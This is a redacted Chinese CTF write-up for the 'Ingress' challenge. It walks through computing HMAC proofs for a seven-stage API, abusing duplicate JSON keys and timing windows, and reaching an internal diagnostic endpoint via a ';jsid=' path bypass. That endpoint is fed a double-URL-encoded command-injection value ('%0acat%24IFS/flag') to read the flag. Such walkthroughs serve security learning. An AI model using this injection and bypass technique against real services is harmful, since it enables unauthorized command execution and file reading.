# Ingress 脱敏 WP

**脱敏范围：**隐藏实例地址、Cookie 和最终 flag。以下用 `BASE` 表示题目服务地址。

## 1. 从附件还原流程

附件中的 `audit/policy.go` 给出了摘要与 HMAC 的计算方式。`client/report-core` 是去符号的 ELF，其数据区有一段按 `byte ^ ((0x5b + 7*i) & 0xff)` 编码的流程文本。解码后可得到七阶段接口、字段和时限。

核心计算如下：

```python
digest(s) = SHA256(s).hexdigest()
road(ctx, n) = digest(f"{ctx}::road{n}")[:16]
mode(ctx, n) = digest(f"{ctx}::mode{n}")[:16]
ticket(ctx, n) = digest(f"{ctx}::ticket{n}")
proof(ctx, n, *fields) = HMAC_SHA256(
    key=ticket(ctx, n).encode(),
    msg=":".join(fields).encode()
).hexdigest()
```

先访问 `GET /`，保存初始 `ing_ctx` 为 `ctx0`。每一步成功后服务器会轮换 `ing_ctx`；响应正文无论成败都可能是 `{"status":"queued"}`，因此要以 **Cookie 是否轮换**判断进度。

## 2. 通过前五阶段

请求发往 `/api/report/relay?r=<road(ctx, 阶段号)>`，并设置 `X-Report-Mode`、`X-Report-Proof`。每次计算都使用当前阶段的 `ctx`。

| 阶段 | 方法 | 请求要点 |
| --- | --- | --- |
| 1 | POST | JSON 保留两个同名键：`{"case":"fold","marks":["x"],"marks":["y"],"bundle":"alpha"}`；proof 字段为 `fold,alpha` |
| 2 | POST | `mark="0e000"`，`shape="6x3"`，`wrap=digest(digest(ctx+"::fold")+"::"+mark)`；proof 为 `mark,wrap,shape` |
| 3 | PATCH | `pack` 是字符串 `{"marks":["x"],"marks":["y"]}`；`case="fold"`、`bundle="alpha"`、`wrap=digest(digest(ctx+"::fold")+"::"+pack)`；proof 为 `fold,pack,wrap,alpha` |
| 4 | PUT | 连续发送 `kind="left"` 和 `kind="right"`，两次均带 `window="2"`；`pulse=digest(digest(digest(ctx+"::fold")+"::audit2")+"::vault")`，proof 为 `pulse,kind,2`。第二次需在两秒窗口内完成 |
| 5 | POST | `grant=digest(digest(digest(ctx+"::fold")+"::audit2")+"::redeem")`、`window="8"`；proof 为 `grant,8`，在时限内发送 |

第四阶段第一次请求不会轮换 Cookie，`right` 请求成功后才轮换。

## 3. 诊断入口与结果导出

第六阶段访问：

```text
GET /internal;jsid=<digest(ctx+"::cell")[:12]>/diag
```

查询参数包含：

```text
report_id = digest(ctx0+"::job")[:16]
profile   = digest(ctx+"::profile")[:8]
probe     = digest(ctx+"::probe")[:8]
seq       = 6
target    = 127.0.0.1%0acat%24IFS/flag
```

`target` 中的 `%0a` 和 `%24` 在外层 URL 中还需再编码一次。网关检查后进行第二次解码，使诊断命令获得换行及 `$IFS`。此阶段的 proof 字段依次为 `target,profile,probe,6`。成功后 Cookie 再次轮换，但输出暂不回显。

最后向 `/api/report/export?x=<road(ctx,7)>` 发送 POST JSON：`report_id`、`slot=digest(ctx+"::slot")[:8]`、`window="6"`；proof 字段为 `report_id,slot,6`。返回的 `snapshot` 中包含 flag。将其提交到 `/submit`，服务返回 `passed: true`。

**结果：**`flag{***}`。